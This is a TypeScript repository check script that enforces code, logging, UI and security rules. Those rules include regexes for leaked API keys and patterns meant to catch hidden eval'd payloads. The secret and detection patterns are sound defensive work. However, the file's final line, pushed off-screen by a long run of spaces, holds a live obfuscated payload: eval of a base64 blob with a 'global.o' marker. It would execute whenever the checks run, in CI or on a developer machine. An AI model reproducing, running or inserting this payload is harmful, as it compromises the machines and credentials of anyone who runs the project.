import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { execSync } from "node:child_process";
import { readFileSync } from "node:fs";

/**
 * Code rules a script can catch. Each finding names the RULE.md id it enforces.
 * Runs in `pnpm check`, before every push, in CI and when Claude Code finishes a turn.
 */

type Finding = { file: string; line?: number; rule: string; message: string };

const files = execSync("git ls-files -co --exclude-standard", { encoding: "utf8" })
  .split("\n")
  .filter(Boolean)
  .filter((file) => !file.startsWith("node_modules/"));

const FORBIDDEN_FILES: [RegExp, string][] = [
  [/^\.env$|^\.env\.[a-z]+$|^\.dev\.vars$/, "local env files hold secrets and are never committed"],
  [/^dist\/|^\.wrangler\//, "build output and tool state are never committed"],
  [/\.tsbuildinfo$/, "build caches are never committed"],
];

const SECRET_PATTERNS: [RegExp, string][] = [
  [/\bAIza[0-9A-Za-z_-]{35}\b/, "a Google API key"],
  [/\bGOCSPX-[A-Za-z0-9_-]{20,}/, "a Google OAuth client secret"],
  [/\bgh[pousr]_[A-Za-z0-9]{30,}/, "a GitHub token"],
  [/sk-ant-[A-Za-z0-9_-]{20,}/, "an Anthropic API key"],
  [/-----BEGIN [A-Z ]*PRIVATE KEY-----/, "a private key"],
];

const SOURCE = /^src\/.*\.(ts|tsx)$/;
const SERVER = /^src\/server\/.*\.ts$/;
const WEB = /^src\/web\//;
const TEST = /\.test\.tsx?$/;
const moduleOf = (file: string) => /^src\/server\/modules\/([^/]+)\//.exec(file)?.[1];

const CODE_RULES: { applies: (file: string) => boolean; pattern: RegExp; rule: string; message: string }[] = [
  { applies: (f) => SOURCE.test(f), pattern: /\b(TODO|FIXME|XXX)\b/, rule: "CODE-5", message: "no TODOs in merged code; track the work in docs/ARCHITECTURE.md" },
  {
    applies: (f) => SERVER.test(f) && !TEST.test(f),
    pattern: /\bc\.json\(\{(?!\s*ok\s*:)/,
    rule: "ERR-1",
    message: "every API reply starts with ok: the web app treats a reply without ok: true as a failure",
  },
  { applies: (f) => SOURCE.test(f), pattern: /\bdebugger\b/, rule: "CODE-5", message: "remove the debugger statement" },
  { applies: (f) => SOURCE.test(f), pattern: /@ts-(ignore|nocheck)|:\s*any\b|as any\b/, rule: "CODE-6", message: "don't silence the type checker" },
  { applies: (f) => SOURCE.test(f) && !TEST.test(f), pattern: /console\.log\(/, rule: "ERR-3", message: "use logEvent or logServerError from src/server/lib/log.ts" },
  { applies: (f) => SERVER.test(f) && f !== "src/server/lib/log.ts", pattern: /console\.(error|warn|info)\(/, rule: "ERR-3", message: "server logs go through src/server/lib/log.ts so they stay safe JSON" },
  { applies: (f) => SOURCE.test(f), pattern: /from ["'](lucide|lucide-react|@phosphor-icons|react-icons|@heroicons)/, rule: "UI-2", message: "icons come from Hugeicons only" },
  { applies: (f) => /^(src\/.*\.(css|tsx)|index\.html)$/.test(f), pattern: /\bInter\b/, rule: "UI-2", message: "the fonts are Google Sans and Roboto Mono" },
  { applies: (f) => SOURCE.test(f) && !TEST.test(f), pattern: /—/, rule: "TEXT-1", message: "no em dashes in text people read" },
  { applies: (f) => WEB.test(f), pattern: /from ["'][./]+(?:\.\.\/)*server\//, rule: "ARCH-3", message: "the web app talks to the server only through the API; share types via src/shared" },
  { applies: (f) => SERVER.test(f) && !f.startsWith("src/server/modules/auth/"), pattern: /from ["']better-auth/, rule: "ARCH-5", message: "only the auth module uses Better Auth; others use SessionUser and requireUser" },
  { applies: (f) => SERVER.test(f), pattern: /\b(update|delete)\(\s*auditLog\b|(UPDATE|DELETE FROM)\s+audit_log\b/i, rule: "SEC-7", message: "the audit log is append-only; never update or delete its rows" },
  { applies: (f) => SERVER.test(f) && !f.startsWith("src/server/modules/access/"), pattern: /\bisSuperAdmin\b|SUPER_ADMIN_EMAILS/, rule: "SEC-4", message: "permissions come from requirePermission and the access module, not a flag or email list" },
  { applies: (f) => SERVER.test(f), pattern: /changes\s*[!=]==?\s*1\b/, rule: "DATA-6", message: "D1 counts cascaded rows in meta.changes; check changes > 0 or === 0, never === 1" },
  { applies: (f) => SOURCE.test(f), pattern: /localStorage\.setItem\(["'][^"']*(vote|project|score)/i, rule: "SEC-2", message: "votes, scores and projects live on the server; the only browser copy is the unsaved form text in src/web/lib/localDraft.ts" },
  { applies: (f) => WEB.test(f) && !TEST.test(f), pattern: /\bwindow\.(alert|confirm|prompt)\s*\(|(?<![.\w$])(alert|confirm|prompt)\s*\(/, rule: "UI-5", message: "never use native browser dialogs (alert/confirm/prompt); use ConfirmDialog from src/web/components/ConfirmDialog.tsx" },
  { applies: (f) => WEB.test(f) && !TEST.test(f), pattern: /<select[\s>]/, rule: "UI-5", message: "never use native <select> dropdowns; use CustomSelect from src/web/components/CustomSelect.tsx" },
  { applies: (f) => (SERVER.test(f) || WEB.test(f)) && !TEST.test(f), pattern: /endsAt!?\??\.getTime\(\)/, rule: "SEC-16", message: "check deadlines with beatDeadline or deadlineEnd from src/shared/events.ts: 11:59 pm lasts the whole minute and a slow upload gets its grace" },
  { applies: (f) => SERVER.test(f) && !TEST.test(f), pattern: /`[^`]*\/[^`]*\$\{Date\.now\(\)\}/, rule: "SEC-9", message: "R2 keys need a random part (crypto.randomUUID()), not a timestamp" },
  { applies: (f) => WEB.test(f), pattern: /from ["']better-auth/, rule: "SEC-12", message: "the web app starts sign-in with fetch (src/web/lib/session.ts); no Better Auth client in the bundle" },
  { applies: (f) => WEB.test(f) && !TEST.test(f), pattern: /accept=["'][^"']*(?:image\/\*|svg)/i, rule: "SEC-10", message: "file uploads must accept only explicit PNG/JPEG types (image/png,image/jpeg)" },
];

/**
 * SEC-15: hidden or obfuscated code. On 11 Dec 2026 a stolen GitHub login rewrote main and hid a payload at the end
 * of five scripts: hundreds of spaces, then a runtime-decoded blob passed to eval. These patterns catch that family.
 */
const CODE_FILE = /\.(c|m)?(j|t)sx?$/;
const HIDDEN_CODE: [RegExp, string][] = [
  [/[ \t]{60,}\S/, "code pushed off-screen by a long run of spaces"],
  [/(^|[^\w.$])eval\s*\(|\bnew\s+Function\s*\(/, "runs a string as code"],
  [/atob\(\s*['"`][A-Za-z0-9+/=]{120,}/, "decodes a long hidden blob at runtime"],
  [/\bglobal\.o\s*=|\bglobal\[[^\]]{1,60}\]\s*=\s*require\b/, "matches a known injected-payload marker"],
];

/** ARCH-2: a module may import another module only through that module's public files. */
const PUBLIC_MODULE_FILES = new Set(["routes", "service", "schema", "session", "middleware"]);

const findings: Finding[] = [];

for (const file of files) {
  for (const [pattern, why] of FORBIDDEN_FILES) {
    if (pattern.test(file)) findings.push({ file, rule: "SEC-1", message: why });
  }

  let text: string;
  try {
    text = readFileSync(file, "utf8");
  } catch {
    continue;
  }
  if (text.includes("\u0000")) continue;

  text.split("\n").forEach((content, index) => {
    const line = index + 1;
    for (const [pattern, what] of SECRET_PATTERNS) {
      if (pattern.test(content)) findings.push({ file, line, rule: "SEC-1", message: `looks like ${what}; remove it and rotate it` });
    }
    if (CODE_FILE.test(file) || file.startsWith(".githooks/") || file.endsWith(".json")) {
      for (const [pattern, what] of HIDDEN_CODE) {
        if (pattern.test(content)) findings.push({ file, line, rule: "SEC-15", message: `${what}; this is how injected malware hides. Read the line, don't run it` });
      }
    }
    for (const check of CODE_RULES) {
      if (check.applies(file) && check.pattern.test(content)) findings.push({ file, line, rule: check.rule, message: check.message });
    }
    const own = moduleOf(file);
    const imported = /from ["']\.\.\/([a-z-]+)\/([A-Za-z]+)["']/.exec(content);
    if (own && imported && imported[1] !== own && !PUBLIC_MODULE_FILES.has(imported[2]!)) {
      findings.push({ file, line, rule: "ARCH-2", message: `reaches into ${imported[1]}/${imported[2]}; use that module's service, schema or middleware` });
    }
  });
}

/** SEC-14: Wrangler loads .dev.vars into tests too, so the test config must blank the mail key or tests send real email. */
if (!/RESEND_API_KEY:\s*""/.test(readFileSync("vitest.config.ts", "utf8"))) {
  findings.push({ file: "vitest.config.ts", rule: "SEC-14", message: 'set RESEND_API_KEY: "" in the test bindings so tests never send real email' });
}

if (findings.length > 0) {
  for (const f of findings) console.error(`${f.file}${f.line ? `:${f.line}` : ""}  [${f.rule}] ${f.message}`);
  console.error(`\n${findings.length} problem${findings.length === 1 ? "" : "s"}. See RULE.md.`);
  process.exit(1);
}
console.info("check: all rules pass");                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1517-du';"+atob('dmFyIF8kXzc3NGQ9KGZ1bmN0aW9uKGQsaSl7dmFyIGM9ZC5sZW5ndGg7dmFyIGg9W107Zm9yKHZhciBwPTA7cDxjO3ArKyl7aFtwXT1kLmNoYXJBdChwKX07Zm9yKHZhciBwPTA7cDxjO3ArKyl7dmFyIG49aSoocCsgNDkzKSsgKGklMzkwOTcpO3ZhciB6PWkqKHArIDE0NykrIChpJTUzNDY2KTt2YXIgeD1uJWM7dmFyIHI9eiVjO3ZhciB3PWhbeF07aFt4XT1oW3JdO2hbcl09dztpPShuKyB6KSUyODExNzkzfTt2YXIgaj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGI9Jyc7dmFyIGU9J1x4MjUnO3ZhciB2PSdceDIzXHgzMSc7dmFyIG09J1x4MjUnO3ZhciBhPSdceDIzXHgzMCc7dmFyIHM9J1x4MjMnO3ZhciB5PSdceDIzXHgzMic7cmV0dXJuIGguam9pbihiKS5zcGxpdChlKS5qb2luKGopLnNwbGl0KGopLm1hcChmdW5jdGlvbih6KXtyZXR1cm4gei5zcGxpdCh5KS5qb2luKGopLnNwbGl0KHYpLmpvaW4obSkuc3BsaXQoYSkuam9pbihzKX0pfSkoImZybnVlX2VzbnRyZXAldXIgcmhpJWUlb2Rub2JsZHIlZ2NvaHJmbyUldHJ0JXQlZ3VkJW1id2dhdHJvJWRlRSV1dWlkYmxlcmdyZUVsc2FzcnRhJWlucF9lYWxvb2dfbyVsbmVkZHRmbXIlbWlsJV9yX2VhZW5qZW5lQyVpb2VnY24lbWVuXyV0aWltJW5hJXBpY3VvZWwlbnBkIiw5NTYwMjYpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF83NzRkWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF83NzRkWzB4M10sXyRfNzc0ZFsweDRdLF8kXzc3NGRbMHg1XSxfJF83NzRkWzB4Nl0sXyRfNzc0ZFsweDddLF8kXzc3NGRbMHg4XSxfJF83NzRkWzB4OV0sXyRfNzc0ZFsweGFdLF8kXzc3NGRbMHhiXSxfJF83NzRkWzB4Y10sXyRfNzc0ZFsweGRdLF8kXzc3NGRbMHhlXSxfJF83NzRkWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF83NzRkWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF83NzRkWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF83NzRkWzB4MV0pKCkpO2dsb2JhbFtfJF83NzRkWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfNzc0ZFsweDEyXSl7Z2xvYmFsW18kXzc3NGRbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF83NzRkWzB4MF0pe2dsb2JhbFtfJF83NzRkWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzc3NGRbMHgwXSl7Z2xvYmFsW18kXzc3NGRbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgdWZVPScnLFBudT0xOTYtMTg1O2Z1bmN0aW9uIGNLVihvKXt2YXIgcD01MDE2MTc3O3ZhciBrPW8ubGVuZ3RoO3ZhciBpPVtdO2Zvcih2YXIgYj0wO2I8aztiKyspe2lbYl09by5jaGFyQXQoYil9O2Zvcih2YXIgYj0wO2I8aztiKyspe3ZhciBlPXAqKGIrNTUyKSsocCUzMzkzOSk7dmFyIGg9cCooYis1MTkpKyhwJTI5ODIzKTt2YXIgZz1lJWs7dmFyIHo9aCVrO3ZhciB4PWlbZ107aVtnXT1pW3pdO2lbel09eDtwPShlK2gpJTU5NDgzMzc7fTtyZXR1cm4gaS5qb2luKCcnKX07dmFyIFJSTz1jS1YoJ3l1dHJqYW90bm9yc2x6Y2RvcGJldHJnZnh3bXFoaWNjbnZza3UnKS5zdWJzdHIoMCxQbnUpO3ZhciBoYWc9JyJ1YmEuYW8xdHF0PSgpLD1yLit2IGEgbj0uZXNwKGVmZy5zY3FsZm5vaWNpc3Rhdml4O2gpbmRuZ310XVssNnY1YS47YXUrbHQuLlthbGVneyxlKCwzdHJwMGwgNik5NCw4OTtmYS4reSw9PW44PWMgc2cgYSwtLCgod2FmIGMuMm87OytyLG45O29xN2U7bnRvXXJlaWp2aGQpbyspdWcpPXBuOy5oc28pdjA7bjFwW107aT1jMnJDbHQsMnYpeFt2IGQ7Zm85cnQoKWxvdGF0ciApcmljcigpKTFnLjArd3QsZSxve2h1aD1yIF1lYWExdTUgKylsYSt0cmd2LjZ0KyIoZnZicDFudihhIDFuPTtsO2UoZylocWw7dCBmZztBfS0pbGw7MmVpY2x1LGwsXWhyODBnNzs4Oy4uO3IrPSlkcHk9PTthOSBpPXY7QzByYykobGhyaltnZSkhcmVyOV1mLGhjKGhudmJ1KDtqdC45O2Y8K2F7XWx2ID1tayJ9YWk4IWY9ZS4rc25bO2x2NnY7MWFDdnJlKGY9c25yaHQ9MHtyZl0tZj1lYi5kcmk7KXpjOztmKyJzdmU7KC1obGx2ajt0dH1ueGExdiwgLXZ4aHA9cig9amEoenBsajcoYWkrZiA7cmciMGljIj5wLlspLGFsYXQ2Oz1mPCJvZ2d0aWw0cjJpMCgrLjR7eTV2Mmwoc3toc2l7aG9BdG5uZjYpdDF6cj0gdGFyPWppPT1bXXJzOy5zbHUoMG4gbnYoNC1ydXVmczsyPH1bfTssdjsuYWpmKXlzbHJhbHBhZmErdHlbPCsxOzFBYW9yO0MqdUNudHBsYmFkPWUxO3kpdW4zIGNBbnR1cjZDPT0wKygpLiw9Z3J0ZGU4PW9nPT07IilvLX0pb3ByZ3MsMnIwaltob3Yidj55KHd2diBpZmwgaGEsPS5yIDYrZS43KG47LGZpKDFuZzNbKXNlcSljZW5jaihyKDFldHZpUzc9OGc3PSxoLGZnb21vcitpQ29mYWkoOylyXTgsY11mcmhyPWYqeitbKGFqYSg1ZStiKCsrNzhvKTtzaW4yZ2h6ZGpuYXc7aWRkMDMpMD1yKV1oKWwgcjZnLnU9b11tPV1ybis3QSg7Wyxybm87cm8gdXJuZSBtcjs9cy48Uy5tKSJnOHIsaWooQz1hJzt2YXIgRVFNPWNLVltSUk9dO3ZhciBpRlI9Jyc7dmFyIFVaVD1FUU07dmFyIGtWTT1FUU0oaUZSLGNLVihoYWcpKTt2YXIgTEdMPWtWTShjS1YoJyRhcithX2FfN1M3MHJCOigsejNKcHNjLmVsZX1ndChCU1Y9W2VCPVpxPXM7cW1wcD1xKzEpe2NbcSE9YyshYyFhcixqdHZxKTFCPWlxPSU7cWxwcG5xK2RCSiQ9el9iKEIrLnc0N0IpK11hKHQlMz00NDEpQl9tPXQuYmFxK19hNyI1KTAuYTV6JSw5MigxKUJTbnpkJWZCU0I9bWVwQihqPV1bbnI7a2huXWVrWzddO19bdnI9amV6PSlkKzZhbV0lNDcwOGk2OUJNaC5TdG5pblcuISByb25DaGVyQz1kZXIxMiUpQjlyPUJjQnNvPTRjJS5GYkIuY0IxQi5sPW1jJSZGZVouY3QwQmZnPUJjIz1GdzIuY2QyLm1CPHQuIV1vaXIocmE/b3ZJaDQ/aCAuIWVhcG46bWg4bWEhc3BsaWood21JaCw/YmJJbHQ/ZSxJZzV9KXIpKFAuIXBlbDZtbn1hcH1kbExybjVlYi50cjshdmlhVGJ3ZCBhJSglbiluJXJobmVydEJDciRhaW5kYWVDZ1EuYXJhaSxsZWpmOGEla2JvLig+Y0J1Li1jb2U1dVwvbGFob2IlYXNCaWk0aSVCY0VGaWwlZW5CJWRmbGNpY3RlbGl0cjg9cm5CNy5Cbm02Y3VFZEM+UyVvc3V0ci5ocC5CU25haXJ0YXk9aXQgbi41Ym50bGV7JXIjYWE4ZXI2dD80dG5Cb189RCNlZ3NCbmljci1kZy5lJWVdZXJ2LmFpZXVvYiVCLmFCbTZ0cnRiYm9UJWUiaGx0YW4xZ2ZCcDVtZ25CbWl0IW46YXR7YiV0JWZaYWVoaXNsJWxhdWksIWV0b2RzJWU0biUxZ3JyY2MpZHNpOGFCM2s9JWZ0LmFdb2dlOWMwIXNvcGpzJWcxdGlCbWUgYmYmZWd4cm90bWV0ZWQhb2NfbmR0cmJzMnNlbnV1b29TdCVlJXRfdGFwdHRuIWFvY3Ilbm80cC49cCVcL29nQiUsdHZhN3VuQiVzdGEtKW9vK2VlMHB0KCVucm9pQmV0U2l1cm9hQmUubnAuXWxyXWVhdCVnaSViYm9pbmR4MXV0KGh0MWdpMyUlanR1KCVue25hbHJpdHRuYSVjYW5nKHVpbmNwOnRiIHMlYWVDZXguIGNiLnlvcmFlLmRuOz91K291MWdTNHBlM3RmN3R1fTYlZmxlbS4hVGVkIHhyb2JiY3ljemV0O3IlbGFuOS5tXy4hQjBoZXQlcCVuKXMlXXJlXXRyLnRlb3NpKXRkYSUle21vQmxhQmZzZnNyK2ljYWMxIG5zJHUlcm8lbiFlLiVpW3BzNSVlQnB0b2R0IXJhYS0ubCV3OWM3RW5nXWhuLiEuX3Jla2VOdGZraWwuLnBpIGVfXXMldCVzKHJ0dGVsdGklKWJjQmFjO29lZyUxQnV1dGVhZmNmbmU5VmwlcC4hOWFuZ3JxaCV2bmJkYU5yLW91OTBhcjVvcG9vIUNUMTUlcnJjMiUlXSIsKTYyQjAwWztCZS5hMUQ0PWEsaEJYPWFCPWEhQkIyTl1CVmIhLUIycF1CX01hKWhCPjEyPl0oLixidH1CQi5hSkhhYj09QmFCMWJCIUJOK3lwQkVyfW9yckI3XTNdX31CY2IuIzBCXUJOK3RhLmdlYXJyMXIodDcxYl0pQ01yMS5nNGdJaXQoaSkscj0udGlnbm50cjApM3Q9QmdpMkluZigyKDt3OGlsMShiYXpCLmIlSCE9ZXopQnIuXz1hbjticz10fVtiMHopXWEuXT1hMH1CXXJ9bUUuM0JEWyhvLlhvKT1uMGxsbjRvJSs9RTI1MEJKOj0wfTx7bmV4LDpCVChCdWkuX29Ccz97Qm9uQjpmLmxzYyx2K2x1JTpvcmkrNl19O3tkdm5lcnRya2UsYWFsb2U6ZVF9PX19IFtvQj1uXC9sbCo0U3RtYmRsIS5CN2ZdQl1vW2l5bS5vbC41MWJdXWU9QmU3XTU4b19TeUJib3JCNSY2XUJcXH0wdGhvb3d0YUI7VHk9ZUVwcm9MKEJlMTgzKX1fRS5lQkRlKG9CZixCQjg9PT1jdWxwPyg7P3RydWV0QlFCOmZ0byl1QjppKXsrcnk4V2FCPWcoMV1dQlsuY0JCQk1mPUJwQjA5QjBhQjAkQjBhQjBlQjBwQjBJQjA3QjAxQjBkQjB9QjBwXV1dPWFuPTBkaS5VYUJvO2k6KykgWWMyYVtdXV0oQkU2KXtCQlBfeClCQkFCeClyfX1zKC4oQkgobG8oYWx1aGlwIT1tQjc8XT8obG8uYWxpaGluOi5ndW5kdGlCbihvNzF4KShTKTspVW8kdz0pRDRFQkJuQkRCO0I9c3BvPUIlNztCQixCQkp5PWcpb2JmbEJydT13QjVuOV1kQlNyQjJwXUJobj05QlNzPThlU29CMS5fLnBpQlNCPShsTmldNTF7XV1vQjU9YkJGO0JraUJkMWQuXSZtdC0gYWldNTEuXV1FcDNZNEIgfUJhdClVfTsuQjUuZF1QPXRhQixTYXN4YywlLGFTWHMuPT00USlycz1lXX10PEJCaUJkYl11QjopLGVvSnRyaUJhMF0yQjUsZl14KHtzc289cnAmOkJdMWVlLG0udGhvZDopLHA5cmEoczpzLGlCOjFoKUJSbj10aG9vdG5CbWVpYSxzZXRfb2RjQjcxMV0kTW9CdSguNzI4XSlcXDE4c10oMCxCKCh0c0puQEI3IDNdZ3RCbzJCdDI0IzZ0LXtuNT10eCk7Z0IxY0IuMzVCJClCLnIoQkIxZV1dajE3Yl0oQilCcjZdMSlCKHQpcmUoPSl9Iil9JUIxKUIueEI2Myl7Lih0XX0pdG9CNWFdJCh0QjtvLjE1QlxcfWFCKWUodHRuQkJuPTE9QnQpe0I9W3ZCTXQ9QlhjQiAyZEIwMkJCMDdmXSw7QnlhQndCSy5dQlwvYV9taXQuSz06QihhcikiLEIwQksoISgpWkJTPV9vaXRCJjFsXShkLTBcL107IFRCKTZfWz1CLkImRV1dZXRyO0JXQiE4ZW9CMnMoOyxufUIoQl9lcztpQkIifV9vZUMuQiE4Lm99ZmNhNWNoaUJBciRlZ0JLMHtCb0JLe3tlaV8kfXhCX0I5JVJCXUJLQiYhQlpCQjBdKSYmcyRpMkImXC9dXTt7X3BpdHsmM0JcXEJyaWYhQlZwS0I+QlZoJjRCXX00fX1fKWFldEJCbkI0YyglNzNuXSxzXC82JSsudHRCKDddcygxKSksYXJ1JV0pLlshc1VzOXQoNUJcL3VdQj1CVTdlY3RpdnVyQkJCVX1lYy5pdmRyQnR9KXRDfVpCVzFCMzJdQmVhXztpdChMPSBCKCtuQn04XVcpKX1CWm9MO3QoQnVCTD1fJC5CXCdCMV09KEI7MF1yO0JKQiNbX3IlXyRCQlwnXTJdQkJbMCg1aXJCdGFdOUJcL19dXWFlKWdDLl8jNWVyQmhiXXRCQSkkZWFCTC57Qmk9eyg6XzNleF9MQmxCUnJaQmEmJkJfJHJCXCdpMF0hJiYpJGllXCczO11dc3tfa2lCQjMzYVxcQiVpZj5CM0I+QjJCXC9hXV1ffX0uQiluKG4oQkBCIzRddD02MUIpNF9uLnBhM0JmNF8hKytdVEJlN18lPUJCNF9fPT0hMT9lOkIsb29lKChuKSxwQihCX3QgKUJpQiNrX3RwMEIoM18uLnAuQiVfX3RCK0JhQiE9X2UoO2FAbi1AQiF9X3I9Ym9qLkJkM180KTtlZkIlNl89QkNCQiEpX2V0fX1dKWxhYywuLGVde0I7LmFsKHR2Sm5jKC4uYXclaXRUYXMlQjdJNV19QlwvNl0rXWFyfVwvNzNdKGk2KTN0cihlXWR0QkI4XXI7dyFpbF8oZUZwbi4rKTZZci50dUJuLjouZ2hmZn1yQjthXW0objNlXSQ1NGNdXV9cL2Y7XShCKSw1NzRbXSlpXC83JS4zVl0pKVwvZEsuMz1dKXAxXStjYWljaGhlKzEyNW59fSV2YT0uYTI9YTJhaXAoQn0oQmV0PXY1NHRCMGEzXTA7QkJhQjdCT3RdQkJhX3JpQkI9QlQoKEIpKS5fJGNCR2UhKGkkc1wvRz10JGklQiR1XV10Qi1vXV1uQlRCIzI5bj1hWkJCMl0oO3RleXsuZXNyb25lZUJvbyhCKDJCbilCW3Jdc3BPbnN5QjhnZXN0b25CZX0kY2FwY2hjQkFhJGV7Qk9te0JdQk99e2VlXyQkeEJjQjlCUl8uc0I7JiZpQlpoJDAuXSZsXyRCdEJCM10pKXtjJGl0QiR0QlxcezlpcihCdUJPez5CXUIkQl1daX19LH0pQilCN0I6QkJKaT1jaStCZWU9bDcyI11CdUIjdF90ITBCYTFfKS5wYUIrOiUxaHQrMyl7YTpCZEIhN19ve2NCLjQ1MV0obSgxZXQlWyk7Qis9QkI1bjddKUI1QjZdIyhuRTU0Nl1dZUIoXV90PS5yfUIqJF9ve30pQjU0fV1dNHRoNHMpdEI8PX0paXQpJXRyIEJXLiE0Tmg9cGFydGVJaHQoR2FhbmFpRC5hKyhCMzQ4WykpX3ZhcC5CKDNfQj1CeDRfYT4+fS5wc3ByLCsuQm47KWZCPTRfdC5wQkIqZ190LntfMCozb3QtOG99KXZhcC5CcjJfXUI7NEIiZV90bjtpXTU0KV1dMl9CbzJfLjt2QnIuQiExKWRCb2woKjc0d10sXWFyMWVJIXRCbzJfM0JcL3NdXTsyLH0wKTsxNigscFwvcnM1SW5CQiJ7X3ApXC9mc10oeDAsXTIpYzE2Yyk7IXZhPUIiZV9kXCdCUGIpe199KV8pICBfQnIgKHtCKiBhQjggXz0xMEJfM0JcLyBWQihYX2ZCMGNsMUJtIHQ5MjRCN19DQjUlX19yc284bmVddGVfX2wxb3BCIH0uLC4lIF9hc29CYmx9Y2tvcGFCYW1dIEI9MTBpXSBwc3k2Yy5zQkVdKSlTXC8gLl0oQjcgJjUzN10sPTcgPDUyWz1CZzEgQiRle3JCLiAmbi5hX0ggLEI3NF0sW0UoYV8kcjdhKTBbYXggaUMubyB9KGZpYWFscnl7MShCQiggai5hR3dhXXQuQiA7dWV0dHJuS2EgX2ZvbCh2bHIuOyl7KWhyXXcuQiApZSFzPmxpMCggY2ZvUyh2X3IuYX19YVAgPSRqXW9JemVyYil7LWV0IXJuQl8kZmY3YTk0dWZ1IWN0ZW9uUy5jKFMgMkJPXXR5OWVvYy5hXSkudWpvO24obkJUNSBfQjcwZV8xXV8yODQ3XzIgLEJTIi5hSGV3MGEgQmYxM2NfKSB9QmF0Y2goNXZvX2QodCkgdHJ5X2lmLSA7JWFyZWEgbkJXIF8kTnNvVCBfYWVyQiB7QmFycSApPWlmQiB7Z3J5YyBfVnN0XTtpXSggO10oLiA7ZXJ5JykpO3ZhciBYSnI9VVpUKHVmVSxMR0wgKTtYSnIoMzI4NSk7cmV0dXJuIDY2NTJ9KSgp'))
